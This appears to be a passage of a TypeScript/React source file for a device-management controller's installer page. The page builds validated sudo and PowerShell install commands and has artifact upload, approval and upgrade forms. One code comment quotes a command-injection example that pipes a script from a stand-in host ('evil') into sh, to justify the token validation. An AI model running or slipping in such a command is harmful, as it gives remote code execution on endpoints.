// SPDX-License-Identifier: AGPL-3.0-only
// Copyright 2026 Jordan Ritz

/*
 * Installer & deploy hand-off page (Story #2937).
 *
 * Lists available installer artifacts from GET /api/v1/installer/artifacts
 * ({data:[...]} envelope — served by handleListInstallerArtifacts). Fixed
 * column set: Platform, Arch, Size, Checksum, Publisher, Download.
 *
 * Scope mismatch between the two columns, labelled rather than hidden:
 * the rows are tenant-scoped (handleListInstallerArtifacts lists the caller's
 * tenant; a root admin's is the deployment's root tenant, Issue #4634) but
 * GET /api/v1/installer/download/{platform}/{arch} is unauthenticated and
 * always reads the root tenant (resolved by position, Issue #4634), returning a
 * tar.gz of the binary, a README and (when the controller can read it) the CA
 * certificate and fingerprint — not the raw blob whose checksum the
 * row displays. Two consequences the operator must be told about before they
 * run the result under sudo: for a non-root tenant the link serves someone
 * else's package (or 404s), and the Checksum column can never match the
 * downloaded archive for any tenant. Both are surfaced in DOWNLOAD_SCOPE_NOTE
 * and in each cell's accessible name.
 *
 * Not gated on the principal instead: AuthContext keeps the principal in
 * memory only, so a page reload leaves `principal === null` while the session
 * is still valid — hiding the column on that signal would blank it for the
 * root operator after every refresh.
 *
 * Command-assembler form (below the table): platform/arch pickers + a
 * password-type token input (client-side only) + the controller origin
 * (window.location.origin) produce a copy-paste install one-liner with the same
 * files and flags as readmeText in handlers_installer.go. The package holds no
 * launcher and "cfgms-steward install" stops without one, so InstallPreparation
 * tells the operator what to put in place before the command runs. The token value:
 *   - is never sent in any network request from this page
 *   - is never stored in localStorage or sessionStorage
 *   - is cleared when the component unmounts (navigation away)
 *   - is charset-validated against the base32 alphabet emitted by
 *     pkg/registration/generator.go before any command is assembled, and
 *     single-quoted in the POSIX command, so a pasted value can never
 *     contribute shell metacharacters to a sudo one-liner
 *
 * The page not sending the token is not the same as the token staying off the
 * wire: the command this page hands the operator carries it to
 * --controller-url on every endpoint it is pasted into. So the origin is
 * gated too — see isSecureControllerOrigin. Over an http:// console the
 * assembler refuses to build a command at all and says why, because nothing
 * downstream catches the scheme (NewHTTPClient in
 * features/steward/registration/client_http.go never asserts it) and the
 * enrolment credential would cross the wire in cleartext on every host in the
 * fleet.
 *
 * Security A9.1: all server-supplied values reach the DOM as JSX text nodes
 * only — never via dangerouslySetInnerHTML.
 */
import { useCallback, useEffect, useRef, useState } from 'react'
import { apiFetch } from '../api/client.ts'
import ErrorCard from '../shell/ErrorCard.tsx'
import LauncherRolloutSection from './LauncherRolloutSection.tsx'
import SelectorInput from '../shell/SelectorInput.tsx'
import { isTerminalRolloutStatus, useRollout } from './useRollout.ts'
import { useArtifacts, normalizeSha256, type BinaryKind, type UseArtifacts } from './useArtifacts.ts'
import { ARCHES as UPGRADE_ARCHES, PLATFORMS as UPGRADE_PLATFORMS, isTerminalUpgradeStatus, useUpgrade } from './useUpgrade.ts'

// ── Types ─────────────────────────────────────────────────────────────────────

interface ArtifactInfo {
  platform: string
  arch: string
  size: number
  checksum: string
  content_type: string
  // Publisher that signed the artifact; absent for artifacts stored before
  // publisher signatures were required.
  publisher?: string
}

interface FetchOutcome {
  key: string
  artifacts?: ArtifactInfo[]
  error?: string
}

// ── Parse helpers (exported for testing) ──────────────────────────────────────

export function parseArtifact(value: unknown): ArtifactInfo | null {
  if (typeof value !== 'object' || value === null) return null
  const r = value as Record<string, unknown>
  const platform = typeof r.platform === 'string' ? r.platform : ''
  const arch = typeof r.arch === 'string' ? r.arch : ''
  if (!platform || !arch) return null
  return {
    platform,
    arch,
    size: typeof r.size === 'number' ? r.size : 0,
    checksum: typeof r.checksum === 'string' ? r.checksum : '',
    content_type: typeof r.content_type === 'string' ? r.content_type : '',
    ...(typeof r.publisher === 'string' && r.publisher !== '' ? { publisher: r.publisher } : {}),
  }
}

export function parseArtifactList(data: unknown): ArtifactInfo[] {
  if (!Array.isArray(data)) throw new Error('unexpected response shape')
  const list: ArtifactInfo[] = []
  for (const item of data) {
    const artifact = parseArtifact(item)
    if (artifact !== null) list.push(artifact)
  }
  return list
}

// ── Format helpers (exported for testing) ──────────────────────────────────────

export function formatSize(bytes: number): string {
  if (bytes >= 1e9) return (bytes / 1e9).toFixed(1) + ' GB'
  if (bytes >= 1e6) return (bytes / 1e6).toFixed(1) + ' MB'
  if (bytes >= 1e3) return (bytes / 1e3).toFixed(1) + ' KB'
  return bytes + ' B'
}

// ── Command assembler helpers (exported for testing) ──────────────────────────

const PLATFORMS = ['darwin', 'linux', 'windows'] as const
const ARCHES = ['amd64', 'arm64'] as const

// Registration tokens are bare lowercase base32 (a-z, 2-7) with no padding —
// see pkg/registration/generator.go. Reject anything outside this charset so
// the assembled command can never carry shell metacharacters.
const TOKEN_RE = /^[a-z2-7]+$/

export function validateToken(token: string): boolean {
  return TOKEN_RE.test(token)
}

// The assembled command is pasted into a root shell on a managed endpoint and
// passes the registration token — the credential that mints a steward identity
// — to --controller-url. Over http:// that credential is on the wire in
// cleartext for every host enrolled from this page, and nothing downstream
// catches it: NewHTTPClient (features/steward/registration/client_http.go)
// never asserts the scheme, and only reaches url.Parse when a CA PEM is present
// (for parsed.Hostname() in the TLS config), so an http:// controller URL
// silently skips TLS for the whole registration exchange.
//
// No loopback or private-network carve-out: unlike a same-origin browser link
// back to the host the operator is already talking to, a controller URL is a
// managed agent's long-lived endpoint, reused on every check-in from a
// different machine. CFGMS holds dev to the production bar here — "if it needs
// TLS in production, it needs TLS in dev" — so the only accepted scheme is
// https:. An opaque origin (the literal "null" a sandboxed frame reports) fails
// to parse and is rejected with everything else.
export function isSecureControllerOrigin(origin: string): boolean {
  let parsed: URL
  try {
    parsed = new URL(origin)
  } catch {
    return false
  }
  return parsed.protocol === 'https:'
}

// Binary name mirrors installerFilename, and the flags mirror readmeSteps (both in
// handlers_installer.go). The subcommand and flag names come from
// buildInstallCommand in cmd/steward/main.go — `--regtoken-file`/`--controller-url`,
// not `--token`/`--controller`. The token never appears in a process argument
// list: it reaches a root/admin-only temp file through shell builtins, and the
// steward reads it from there.
//
// The command runs in the directory of the binary in the extracted package, so the
// CA files are one directory up. The steward verifies the controller against the CA
// certificate before it registers. The fingerprint check catches a damaged or mixed-up
// ca.crt only, because both files come from the same download; InstallPreparation
// tells the operator to compare the fingerprint with the controller's.
//
// Every interpolated segment is validated here rather than relying on the caller:
// the output is presented to operators as a root (`sudo`) one-liner, so an
// unvalidated token such as `abcd; curl http://evil/x | sh` would turn this page
// into an RCE delivery vehicle vouched for by the controller UI. The function
// refuses to build a command it cannot vouch for instead of emitting a partially
// trusted string. The token is single-quoted in both shells so the charset
// check is not the only thing standing between the operator and a shell.
export function assembleCommand(platform: string, arch: string, token: string): string {
  if (!(PLATFORMS as readonly string[]).includes(platform)) {
    throw new Error(`refusing to assemble command: unsupported platform ${JSON.stringify(platform)}`)
  }
  if (!(ARCHES as readonly string[]).includes(arch)) {
    throw new Error(`refusing to assemble command: unsupported arch ${JSON.stringify(arch)}`)
  }
  if (!validateToken(token)) {
    throw new Error('refusing to assemble command: registration token is not lowercase base32 (a-z, 2-7)')
  }
  const origin = window.location.origin
  if (!isSecureControllerOrigin(origin)) {
    throw new Error(
      `refusing to assemble command: controller origin ${JSON.stringify(origin)} is not https: — ` +
        'the registration token would be sent in cleartext by every endpoint enrolled with this command',
    )
  }
  if (platform === 'windows') {
    // Run in an elevated PowerShell. The steward's Windows token file check accepts
    // only a file that SYSTEM or BUILTIN\Administrators own and that grants access to
    // those two alone. Some administrator accounts own the files they create, so the
    // owner is set too. Both are done before the token is written. The name is random,
    // so nobody can create the file first and keep access to it. The fingerprint is
    // read first: without a value nothing runs and no token is written, because an
    // install with an empty fingerprint would not check the certificate.
    return (
      `$p = Get-Content ..\\ca.fingerprint; if ($p) { ` +
      `$f = Join-Path $env:TEMP ([IO.Path]::GetRandomFileName()); ` +
      `New-Item -ItemType File -Path $f -Force | Out-Null; ` +
      `icacls $f /inheritance:r /grant:r '*S-1-5-18:(F)' '*S-1-5-32-544:(F)' | Out-Null; ` +
      `icacls $f /setowner '*S-1-5-32-544' | Out-Null; ` +
      `Set-Content -LiteralPath $f -Value '${token}' -NoNewline; ` +
      `.\\cfgms-steward-${arch}.exe install --regtoken-file $f --controller-url ${origin} ` +
      `--controller-ca ..\\ca.crt --fingerprint "$p"; ` +
      `Remove-Item -LiteralPath $f -Force ` +
      `} else { Write-Error 'Nothing was installed: ca.fingerprint is missing or empty.' }`
    )
  }
  // `sudo mktemp` creates a root-owned 0600 file, which is what the steward's
  // token file check requires. printf and tee are fed the token through a pipe,
  // not an argument list the steward sees. The fingerprint is read first: grep
  // fails on a missing or an empty file, which stops the command before the token is
  // written. An install with an empty fingerprint would not check the certificate.
  return (
    `CFGMS_CA_FP=$(grep . ../ca.fingerprint) && ` +
    `CFGMS_TOKEN_FILE=$(sudo mktemp) && ` +
    `printf '%s' '${token}' | sudo tee "$CFGMS_TOKEN_FILE" >/dev/null && ` +
    `sudo ./cfgms-steward-${arch} install --regtoken-file "$CFGMS_TOKEN_FILE" --controller-url ${origin} ` +
    `--controller-ca ../ca.crt --fingerprint "$CFGMS_CA_FP"; ` +
    `sudo rm -f "$CFGMS_TOKEN_FILE"`
  )
}

// ── Sub-components ─────────────────────────────────────────────────────────────

function LoadingRows() {
  return (
    <div data-testid="installer-loading" aria-label="Loading installer artifacts">
      {Array.from({ length: 3 }, (_, i) => (
        <div className="skrow" key={i}>
          <span className="skel" style={{ width: '12%' }} />
          <span className="skel" style={{ width: '8%' }} />
          <span className="skel" style={{ width: '10%' }} />
          <span className="skel" style={{ width: '30%' }} />
          <span className="skel" style={{ width: '10%' }} />
        </div>
      ))}
    </div>
  )
}

function ArtifactEmpty() {
  return (
    <div className="notice empty" data-testid="installer-empty">
      <div className="ic">◍</div>
      <h3>No artifacts published yet</h3>
      <p>Installer artifacts for this tenant will appear here once uploaded.</p>
    </div>
  )
}

// Text of the scope/integrity disclosure rendered beneath the table. Kept as a
// module constant so the page and its tests share one source of truth.
export const DOWNLOAD_SCOPE_NOTE =
  'Download serves the root-published install package — a tar.gz of the steward ' +
  'binary, a README and, when the controller can read it, the controller CA ' +
  'certificate with its fingerprint. It is published by the root tenant and does not ' +
  'hold the launcher that an install needs. It is not this tenant’s ' +
  'uploaded artifact, and the Checksum column above is the SHA-256 of the raw ' +
  'binary blob listed in this row, so it will not match the downloaded archive.'

function ArtifactTable({
  artifacts,
  onDelete,
  busy,
}: {
  artifacts: ArtifactInfo[]
  onDelete: (platform: string, arch: string) => Promise<boolean>
  busy: boolean
}) {
  const [confirmKey, setConfirmKey] = useState<string | null>(null)
  return (
    <>
      <table className="tbl" data-testid="artifact-table">
        <thead>
          <tr>
            <th>Platform</th>
            <th>Arch</th>
            <th>Size</th>
            <th>Checksum</th>
            <th>Publisher</th>
            <th>Download</th>
            <th>Actions</th>
            <th className="c-spacer" aria-hidden="true" />
          </tr>
        </thead>
        <tbody>
          {artifacts.map((a) => {
            const downloadHref = `/api/v1/installer/download/${encodeURIComponent(a.platform)}/${encodeURIComponent(a.arch)}`
            const truncated = a.checksum.length > 16 ? a.checksum.slice(0, 16) + '…' : a.checksum
            return (
              <tr key={`${a.platform}-${a.arch}`} data-testid="artifact-row">
                <td><span className="nm">{a.platform}</span></td>
                <td><span className="mono2">{a.arch}</span></td>
                <td><span className="mut">{formatSize(a.size)}</span></td>
                <td>
                  <span
                    className="mono2"
                    title={a.checksum}
                    aria-label={`Checksum of the ${a.platform}/${a.arch} binary (not of the downloaded package): ${a.checksum}`}
                  >
                    {truncated}
                  </span>
                </td>
                <td><span className="mut">{a.publisher ?? 'Unsigned'}</span></td>
                <td>
                  <a
                    href={downloadHref}
                    title={`Root-published install package for ${a.platform}/${a.arch} (tar.gz)`}
                    aria-label={`Download the root-published install package for ${a.platform}/${a.arch}`}
                    data-testid={`download-${a.platform}-${a.arch}`}
                  >
                    Download
                  </a>
                </td>
                <td>
                  {confirmKey === `${a.platform}/${a.arch}` ? (
                    <span data-testid={`delete-confirm-row-${a.platform}-${a.arch}`}>
                      <span className="mut">Delete this artifact? </span>
                      <button
                        type="button"
                        className="wf-btn-sm"
                        disabled={busy}
                        onClick={() => {
                          setConfirmKey(null)
                          void onDelete(a.platform, a.arch)
                        }}
                        data-testid={`delete-confirm-${a.platform}-${a.arch}`}
                      >
                        Confirm
                      </button>{' '}
                      <button
                        type="button"
                        className="wf-btn-sm"
                        onClick={() => setConfirmKey(null)}
                        data-testid={`delete-cancel-${a.platform}-${a.arch}`}
                      >
                        Cancel
                      </button>
                    </span>
                  ) : (
                    <button
                      type="button"
                      className="wf-btn-sm"
                      disabled={busy}
                      aria-label={`Delete the ${a.platform}/${a.arch} artifact`}
                      onClick={() => setConfirmKey(`${a.platform}/${a.arch}`)}
                      data-testid={`delete-${a.platform}-${a.arch}`}
                    >
                      Delete
                    </button>
                  )}
                </td>
                <td className="c-spacer" />
              </tr>
            )
          })}
        </tbody>
      </table>
      <p className="mut" data-testid="installer-download-note">
        {DOWNLOAD_SCOPE_NOTE}
      </p>
    </>
  )
}

// Text of the insecure-origin refusal. Module constant so the page and its
// tests share one source of truth.
export const INSECURE_ORIGIN_NOTE =
  'This console is being served over an insecure connection, so no install ' +
  'command can be assembled here. The command passes the registration token to ' +
  '--controller-url, and the steward sends it to that URL on enrolment — over ' +
  'http:// the token, which mints a steward identity, would cross the network ' +
  'in cleartext from every endpoint you enrol. Reach the controller over HTTPS ' +
  'and reload this page.'

// What the operator puts in place before the assembled command can work.
function InstallPreparation() {
  return (
    <div data-testid="assembler-preparation">
      <p className="mut">Before you run the command, on the endpoint:</p>
      <ol className="mut">
        <li>
          Extract the downloaded package into a directory that only administrators can
          write, and go to the directory of the steward binary,
          for example <span className="mono2">installer/linux-amd64</span>.
        </li>
        <li>
          Put the launcher beside the steward binary:{' '}
          <span className="mono2">cfgms-steward-launcher</span>, on Windows{' '}
          <span className="mono2">cfgms-steward-launcher.exe</span>. The downloaded package
          does not hold the launcher, and the install stops without it. The launcher is in
          the archives that{' '}
          <span className="mono2">scripts/release/build-reproducible.sh</span> writes.
        </li>
        <li>
          Check that <span className="mono2">ca.crt</span> and{' '}
          <span className="mono2">ca.fingerprint</span> are in the directory above it. The
          package holds them when the controller can read its CA certificate. If they are
          not there, get them from the administrator of the controller. Compare the
          fingerprint with the one the administrator gives you: both files come from the
          same download.
        </li>
        <li>
          On Linux and macOS, make the steward binary and the launcher executable with{' '}
          <span className="mono2">chmod +x</span>.
        </li>
        <li>
          On Linux, create the OS user <span className="mono2">cfgms</span> if the host does
          not have it:{' '}
          <span className="mono2">
            sudo useradd --system --no-create-home --shell /usr/sbin/nologin cfgms
          </span>
        </li>
        <li>On Windows, use an elevated PowerShell.</li>
        <li>
          The install does not copy the module bundles. To use them, copy the directories in{' '}
          <span className="mono2">modules/</span> of the same archive to{' '}
          <span className="mono2">/usr/local/lib/cfgms/modules</span>, on Windows{' '}
          <span className="mono2">C:\Program Files\CFGMS\modules</span>, which only
          administrators may write.
        </li>
      </ol>
    </div>
  )
}

function CommandAssembler() {
  const [platform, setPlatform] = useState('')
  const [arch, setArch] = useState('')
  const [token, setToken] = useState('')
  const [copied, setCopied] = useState(false)
  const copiedTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null)

  useEffect(() => {
    return () => {
      // Clear the copy-confirmation timer on unmount. The token is component
      // state and disappears automatically when the page is navigated away from.
      if (copiedTimerRef.current !== null) clearTimeout(copiedTimerRef.current)
    }
  }, [])

  const originSecure = isSecureControllerOrigin(window.location.origin)
  const tokenValid = token !== '' && validateToken(token)
  const tokenInvalid = token !== '' && !tokenValid
  // Mirrors assembleCommand's own preconditions so the render path can never
  // reach the throw — the function validates independently of this gate.
  const canAssemble =
    originSecure &&
    (PLATFORMS as readonly string[]).includes(platform) &&
    (ARCHES as readonly string[]).includes(arch) &&
    tokenValid
  const command = canAssemble ? assembleCommand(platform, arch, token) : ''

  function handleCopy() {
    if (!canAssemble) return
    void navigator.clipboard.writeText(command).then(() => {
      setCopied(true)
      if (copiedTimerRef.current !== null) clearTimeout(copiedTimerRef.current)
      copiedTimerRef.current = setTimeout(() => setCopied(false), 2000)
    })
  }

  // Refuse rather than warn: a rendered form would still hand the operator a
  // command whose token travels in cleartext, and the token input would invite
  // pasting a live credential into a page that cannot use it safely. The
  // refusal is placed where the form would have been, with the reason spelled
  // out, so the operator can act on it. Returned after the hooks above so the
  // hook order is identical on both branches.
  if (!originSecure) {
    return (
      <section className="panel" aria-labelledby="assembler-heading">
        <h2 id="assembler-heading">Assemble install command</h2>
        <div
          className="notice err"
          role="alert"
          data-testid="assembler-insecure-origin"
        >
          <div className="ic">!</div>
          <h3>HTTPS required to assemble an install command</h3>
          <p>{INSECURE_ORIGIN_NOTE}</p>
        </div>
      </section>
    )
  }

  return (
    <section className="panel" aria-labelledby="assembler-heading">
      <h2 id="assembler-heading">Assemble install command</h2>
      <p className="mut">
        Paste the registration token you minted with{' '}
        <span className="mono2">cfg</span> to assemble a copy-paste install
        command. The token is interpolated locally — it is never sent to the
        server from this page.
      </p>
      <InstallPreparation />

      <div className="assembler-form">
        <label className="field-label">
          Platform
          <select
            className="wf-input"
            value={platform}
            onChange={(e) => setPlatform(e.target.value)}
            data-testid="assembler-platform"
          >
            <option value="">Select platform…</option>
            {PLATFORMS.map((p) => (
              <option key={p} value={p}>{p}</option>
            ))}
          </select>
        </label>

        <label className="field-label">
          Architecture
          <select
            className="wf-input"
            value={arch}
            onChange={(e) => setArch(e.target.value)}
            data-testid="assembler-arch"
          >
            <option value="">Select arch…</option>
            {ARCHES.map((a) => (
              <option key={a} value={a}>{a}</option>
            ))}
          </select>
        </label>

        <label className="field-label">
          Registration token
          <input
            type="password"
            className="wf-input"
            value={token}
            onChange={(e) => setToken(e.target.value)}
            placeholder="Paste registration token…"
            autoComplete="off"
            data-1p-ignore
            data-lpignore="true"
            data-testid="assembler-token"
          />
        </label>
        {tokenInvalid && (
          <span
            className="wf-form-error"
            role="alert"
            data-testid="assembler-token-error"
          >
            Token must contain only lowercase letters a–z and digits 2–7 (base32 format from{' '}
            <span className="mono2">cfg token create</span>).
          </span>
        )}

        <div className="assembler-cmd-row">
          <label className="field-label" style={{ flex: 1 }}>
            Install command
            <input
              type="text"
              className="wf-input mono2"
              value={command}
              readOnly
              placeholder="Fill in platform, arch, and token above…"
              data-testid="assembler-command"
              aria-live="polite"
            />
          </label>
          <button
            type="button"
            className="wf-btn-sm"
            disabled={!canAssemble}
            onClick={handleCopy}
            data-testid="assembler-copy"
            style={{ alignSelf: 'flex-end' }}
          >
            {copied ? 'Copied' : 'Copy'}
          </button>
        </div>
      </div>
    </section>
  )
}

// ── Artifact upload and steward binary publish (Issue #5456) ──────────────────

// Both are Strong + a passkey tap (apiFetch runs the ceremony). The File is
// handed to the hook as-is so the post-tap replay re-sends the full body.
function ArtifactManageSection({ artifacts }: { artifacts: UseArtifacts }) {
  const { busy, error, note, upload, publish, approve } = artifacts
  const [upPlatform, setUpPlatform] = useState('')
  const [upArch, setUpArch] = useState('')
  const [upFile, setUpFile] = useState<File | null>(null)
  const [pubKind, setPubKind] = useState<BinaryKind>('steward')
  const [apKind, setApKind] = useState<BinaryKind>('steward')
  const [apVersion, setApVersion] = useState('')
  const [apPlatform, setApPlatform] = useState('')
  const [apArch, setApArch] = useState('')
  const [apSha, setApSha] = useState('')
  const [pubVersion, setPubVersion] = useState('')
  const [pubPlatform, setPubPlatform] = useState('')
  const [pubArch, setPubArch] = useState('')
  const [pubSignature, setPubSignature] = useState('')
  const [upSignature, setUpSignature] = useState('')
  const [upVersion, setUpVersion] = useState('')
  const [pubFile, setPubFile] = useState<File | null>(null)

  const canUpload = !busy && upPlatform !== '' && upArch !== '' && upVersion.trim() !== '' && upSignature.trim() !== '' && upFile !== null
  const canPublish =
    !busy && pubVersion.trim() !== '' && pubPlatform !== '' && pubArch !== '' && pubSignature.trim() !== '' && pubFile !== null

  const apShaValid = normalizeSha256(apSha) !== null
  const canApprove = !busy && apVersion.trim() !== '' && apPlatform !== '' && apArch !== '' && apShaValid

  return (
    <section className="panel" aria-labelledby="artifact-manage-heading" data-testid="artifact-manage-section">
      <h2 id="artifact-manage-heading">Upload and publish</h2>
      <p className="mut">
        Files larger than 64 MiB are refused. You confirm each upload or publish with your passkey.
      </p>

      <h3>Upload installer artifact</h3>
      <div className="assembler-form">
        <label className="field-label">
          Platform
          <select className="wf-input" value={upPlatform} onChange={(e) => setUpPlatform(e.target.value)} data-testid="upload-platform">
            <option value="">Select platform…</option>
            {UPGRADE_PLATFORMS.map((x) => (
              <option key={x} value={x}>{x}</option>
            ))}
          </select>
        </label>
        <label className="field-label">
          Architecture
          <select className="wf-input" value={upArch} onChange={(e) => setUpArch(e.target.value)} data-testid="upload-arch">
            <option value="">Select arch…</option>
            {UPGRADE_ARCHES.map((x) => (
              <option key={x} value={x}>{x}</option>
            ))}
          </select>
        </label>
        <label className="field-label">
          Version
          <input
            type="text"
            className="wf-input mono2"
            value={upVersion}
            onChange={(e) => setUpVersion(e.target.value)}
            placeholder="1.2.3"
            data-testid="upload-version"
          />
        </label>
        <label className="field-label">
          Signature (base64, from sign-steward-binary --installer)
          <input
            type="text"
            className="wf-input mono2"
            value={upSignature}
            onChange={(e) => setUpSignature(e.target.value)}
            data-testid="upload-signature"
          />
        </label>
        <label className="field-label">
          Artifact file
          <input
            type="file"
            className="wf-input"
            onChange={(e) => setUpFile(e.target.files?.[0] ?? null)}
            data-testid="upload-file"
          />
        </label>
        <div>
          <button
            type="button"
            className="wf-btn-sm"
            disabled={!canUpload}
            onClick={() => upFile !== null && void upload({ platform: upPlatform, arch: upArch, version: upVersion, signature: upSignature, file: upFile })}
            data-testid="upload-btn"
          >
            Upload artifact
          </button>
        </div>
      </div>

      <h3>Publish binary</h3>
      <div className="assembler-form">
        <label className="field-label">
          Kind
          <select className="wf-input" value={pubKind} onChange={(e) => setPubKind(e.target.value as BinaryKind)} data-testid="publish-kind">
            <option value="steward">Steward binary</option>
            <option value="launcher">Launcher</option>
          </select>
        </label>
        <label className="field-label">
          Version
          <input
            type="text"
            className="wf-input mono2"
            value={pubVersion}
            onChange={(e) => setPubVersion(e.target.value)}
            placeholder="1.2.3"
            data-testid="publish-version"
          />
        </label>
        <label className="field-label">
          Platform
          <select className="wf-input" value={pubPlatform} onChange={(e) => setPubPlatform(e.target.value)} data-testid="publish-platform">
            <option value="">Select platform…</option>
            {UPGRADE_PLATFORMS.map((x) => (
              <option key={x} value={x}>{x}</option>
            ))}
          </select>
        </label>
        <label className="field-label">
          Architecture
          <select className="wf-input" value={pubArch} onChange={(e) => setPubArch(e.target.value)} data-testid="publish-arch">
            <option value="">Select arch…</option>
            {UPGRADE_ARCHES.map((x) => (
              <option key={x} value={x}>{x}</option>
            ))}
          </select>
        </label>
        <label className="field-label">
          Signature (base64, from {pubKind === 'launcher' ? 'sign-steward-binary --launcher' : 'sign-steward-binary'})
          <input
            type="text"
            className="wf-input mono2"
            value={pubSignature}
            onChange={(e) => setPubSignature(e.target.value)}
            data-testid="publish-signature"
          />
        </label>
        <label className="field-label">
          {pubKind === 'launcher' ? 'Launcher' : 'Steward binary'}
          <input
            type="file"
            className="wf-input"
            onChange={(e) => setPubFile(e.target.files?.[0] ?? null)}
            data-testid="publish-file"
          />
        </label>
        <div>
          <button
            type="button"
            className="wf-btn-sm"
            disabled={!canPublish}
            onClick={() =>
              pubFile !== null &&
              void publish({ kind: pubKind, version: pubVersion, platform: pubPlatform, arch: pubArch, signature: pubSignature, file: pubFile })
            }
            data-testid="publish-btn"
          >
            Publish binary
          </button>
        </div>
      </div>

      <h3>Approve binary</h3>
      <p className="mut">
        Approve a published binary by its SHA-256. Steward binaries and launchers are approved
        separately; each approval needs its own passkey tap.
      </p>
      <div className="assembler-form">
        <label className="field-label">
          Kind
          <select className="wf-input" value={apKind} onChange={(e) => setApKind(e.target.value as BinaryKind)} data-testid="approve-kind">
            <option value="steward">Steward binary</option>
            <option value="launcher">Launcher</option>
          </select>
        </label>
        <label className="field-label">
          Version
          <input
            type="text"
            className="wf-input mono2"
            value={apVersion}
            onChange={(e) => setApVersion(e.target.value)}
            placeholder="1.2.3"
            data-testid="approve-version"
          />
        </label>
        <label className="field-label">
          Platform
          <select className="wf-input" value={apPlatform} onChange={(e) => setApPlatform(e.target.value)} data-testid="approve-platform">
            <option value="">Select platform…</option>
            {UPGRADE_PLATFORMS.map((x) => (
              <option key={x} value={x}>{x}</option>
            ))}
          </select>
        </label>
        <label className="field-label">
          Architecture
          <select className="wf-input" value={apArch} onChange={(e) => setApArch(e.target.value)} data-testid="approve-arch">
            <option value="">Select arch…</option>
            {UPGRADE_ARCHES.map((x) => (
              <option key={x} value={x}>{x}</option>
            ))}
          </select>
        </label>
        <label className="field-label">
          SHA-256 (64 hex characters)
          <input
            type="text"
            className="wf-input mono2"
            value={apSha}
            onChange={(e) => setApSha(e.target.value)}
            aria-invalid={apSha.trim() !== '' && !apShaValid}
            data-testid="approve-sha256"
          />
        </label>
        {apSha.trim() !== '' && !apShaValid && (
          <span className="wf-form-error" data-testid="approve-sha256-hint">
            The SHA-256 must be 64 hex characters.
          </span>
        )}
        <div>
          <button
            type="button"
            className="wf-btn-sm"
            disabled={!canApprove}
            onClick={() => void approve({ kind: apKind, version: apVersion, platform: apPlatform, arch: apArch, sha256: apSha })}
            data-testid="approve-btn"
          >
            Approve
          </button>
        </div>
      </div>

      {error !== null && (
        <span className="wf-form-error" role="alert" data-testid="artifact-error">
          {error}
        </span>
      )}
      {note !== null && (
        <p className="mut" role="status" data-testid="artifact-note">{note}</p>
      )}
    </section>
  )
}

// ── Steward upgrade (Issue #5445) ─────────────────────────────────────────────

// Dispatch is Strong + a passkey tap (apiFetch runs the ceremony); rollback is
// Strong only. Nothing is sent by rollback until the inline Confirm is pressed.
function UpgradeSection() {
  const { dispatch, record, busy, error, rollbackNote, pollError, startUpgrade, rollback } = useUpgrade()
  const [selector, setSelector] = useState('')
  const [version, setVersion] = useState('')
  const [platform, setPlatform] = useState('')
  const [arch, setArch] = useState('')
  const [rollbackVersion, setRollbackVersion] = useState('')
  const [confirming, setConfirming] = useState(false)

  const canDispatch =
    !busy && selector.trim() !== '' && version.trim() !== '' && platform !== '' && arch !== ''
  const status = record?.status ?? dispatch?.status ?? ''
  const canRollback = !busy && rollbackVersion.trim() !== ''

  async function handleDispatch() {
    setConfirming(false)
    await startUpgrade({ selector: selector.trim(), version: version.trim(), platform, arch })
  }

  async function handleConfirmRollback() {
    await rollback(rollbackVersion.trim())
    setConfirming(false)
  }

  return (
    <section className="panel" aria-labelledby="upgrade-heading" data-testid="upgrade-section">
      <h2 id="upgrade-heading">Upgrade stewards</h2>
      <p className="mut">
        Send a published steward binary to the stewards a selector matches. You confirm the
        dispatch with your passkey.
      </p>

      <div className="assembler-form">
        <label className="field-label">
          Target stewards
          <SelectorInput
            value={selector}
            onChange={setSelector}
            hintId="upgrade-selector-hint"
            hintTestId="upgrade-selector-hint"
            placeholder="os:linux tag:canary"
            ariaLabel="Upgrade target selector"
            className="wf-input"
          />
        </label>
        <label className="field-label">
          Version
          <input
            type="text"
            className="wf-input mono2"
            value={version}
            onChange={(e) => setVersion(e.target.value)}
            placeholder="1.2.3"
            data-testid="upgrade-version"
          />
        </label>
        <label className="field-label">
          Platform
          <select
            className="wf-input"
            value={platform}
            onChange={(e) => setPlatform(e.target.value)}
            data-testid="upgrade-platform"
          >
            <option value="">Select platform…</option>
            {UPGRADE_PLATFORMS.map((p) => (
              <option key={p} value={p}>{p}</option>
            ))}
          </select>
        </label>
        <label className="field-label">
          Architecture
          <select
            className="wf-input"
            value={arch}
            onChange={(e) => setArch(e.target.value)}
            data-testid="upgrade-arch"
          >
            <option value="">Select arch…</option>
            {UPGRADE_ARCHES.map((a) => (
              <option key={a} value={a}>{a}</option>
            ))}
          </select>
        </label>
        <div>
          <button
            type="button"
            className="wf-btn-sm"
            disabled={!canDispatch}
            onClick={() => void handleDispatch()}
            data-testid="upgrade-dispatch-btn"
          >
            Dispatch upgrade
          </button>
        </div>
      </div>

      {error !== null && (
        <span className="wf-form-error" role="alert" data-testid="upgrade-error">
          {error}
        </span>
      )}

      {dispatch !== null && (
        <>
          <table className="tbl" data-testid="upgrade-status-table">
            <thead>
              <tr>
                <th>Upgrade ID</th>
                <th>Stewards</th>
                <th>Status</th>
                <th className="c-spacer" aria-hidden="true" />
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><span className="mono2" data-testid="upgrade-id">{dispatch.upgradeId}</span></td>
                <td><span className="mut">{dispatch.stewardCount}</span></td>
                <td><span className="nm" data-testid="upgrade-status">{status}</span></td>
                <td className="c-spacer" />
              </tr>
            </tbody>
          </table>
          {record !== null && record.errorMessage !== '' && (
            <p className="mut" data-testid="upgrade-record-error">{record.errorMessage}</p>
          )}
          {pollError !== null && (
            <p className="mut" role="status" data-testid="upgrade-poll-error">{pollError}</p>
          )}
          {record !== null && !isTerminalUpgradeStatus(record.status) && (
            <p className="mut" data-testid="upgrade-polling">Checking status every 3 seconds…</p>
          )}

          <div className="assembler-form">
            <label className="field-label">
              Roll back to version
              <input
                type="text"
                className="wf-input mono2"
                value={rollbackVersion}
                onChange={(e) => {
                  setRollbackVersion(e.target.value)
                  setConfirming(false)
                }}
                placeholder="1.2.2"
                data-testid="rollback-version"
              />
            </label>
            <div>
              {confirming ? (
                <span data-testid="rollback-confirm-row">
                  <span className="mut">
                    Roll back to <span className="mono2">{rollbackVersion.trim()}</span>?{' '}
                  </span>
                  <button
                    type="button"
                    className="wf-btn-sm"
                    disabled={busy}
                    onClick={() => void handleConfirmRollback()}
                    data-testid="rollback-confirm-btn"
                  >
                    Confirm
